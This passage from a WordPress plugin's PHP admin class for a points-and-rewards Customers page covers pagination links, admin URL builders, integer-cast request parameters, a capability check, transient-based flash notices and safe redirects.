			echo '<a class="acds-btn acds-btn--secondary acds-btn--sm" href="' . esc_url( $url_for( $paged - 1 ) ) . '">'
				. esc_html__( '← Previous', 'australcode-points-rewards' ) . '</a>';
		}
		if ( $paged < $pages ) {
			echo '<a class="acds-btn acds-btn--secondary acds-btn--sm" href="' . esc_url( $url_for( $paged + 1 ) ) . '">'
				. esc_html__( 'Next →', 'australcode-points-rewards' ) . '</a>';
		}
		echo '</span></div>';
	}

	private function list_page_url( int $paged ): string {
		$args   = array(
			'page'  => self::PAGE_SLUG,
			'paged' => $paged,
		);
		$search = $this->search_term();
		if ( '' !== $search ) {
			$args['s'] = $search;
		}
		return add_query_arg( $args, admin_url( 'admin.php' ) );
	}

	private function detail_url( int $user_id, int $paged = 0 ): string {
		$args = array(
			'page' => self::PAGE_SLUG,
			'user' => $user_id,
		);
		if ( $paged > 0 ) {
			$args['paged'] = $paged;
		}
		return add_query_arg( $args, admin_url( 'admin.php' ) );
	}

	private function requested_user_id(): int {
		// phpcs:ignore WordPress.Security.NonceVerification.Recommended -- read-only navigation param, no state change.
		return isset( $_GET['user'] ) ? max( 0, (int) $_GET['user'] ) : 0;
	}

	private function current_page(): int {
		// phpcs:ignore WordPress.Security.NonceVerification.Recommended -- read-only pagination param, no state change.
		$paged = isset( $_GET['paged'] ) ? (int) $_GET['paged'] : 1;
		return max( 1, $paged );
	}

	private function guard(): void {
		if ( ! current_user_can( self::CAPABILITY ) ) {
			wp_die( esc_html__( 'You are not allowed to manage Australcode Rewards customers.', 'australcode-points-rewards' ) );
		}
	}

	/**
	 * @param array<string,mixed> $data Lo enviado, para repoblar el formulario tras un
	 *                                  rechazo. Sólo tiene sentido con `$type` de error.
	 */
	private function flash( string $type, string $message, array $data = array() ): void {
		self::set_flash( $type, $message, $data );
	}

	/**
	 * Sets a one-shot admin notice shown on the next Customers page render. Public +
	 * static so the Pro tools (CustomerAdminPro), which redirect back to this page,
	 * can surface their own results through the same notice channel.
	 *
	 * @param array<string,mixed> $data Lo enviado, para repoblar el formulario tras un
	 *                                  rechazo. Sólo tiene sentido con `$type` de error.
	 */
	public static function set_flash( string $type, string $message, array $data = array() ): void {
		set_transient(
			self::FLASH_PREFIX . get_current_user_id(),
			array(
				'type'    => $type,
				'message' => $message,
				'data'    => $data,
			),
			MINUTE_IN_SECONDS
		);
	}


	private function redirect_to_detail( int $user_id ): void {
		wp_safe_redirect( $this->detail_url( $user_id ) );
		exit;
	}

	private function redirect_to_list(): void {
		wp_safe_redirect( admin_url( 'admin.php?page=' . self::PAGE_SLUG ) );
		exit;
	}
}
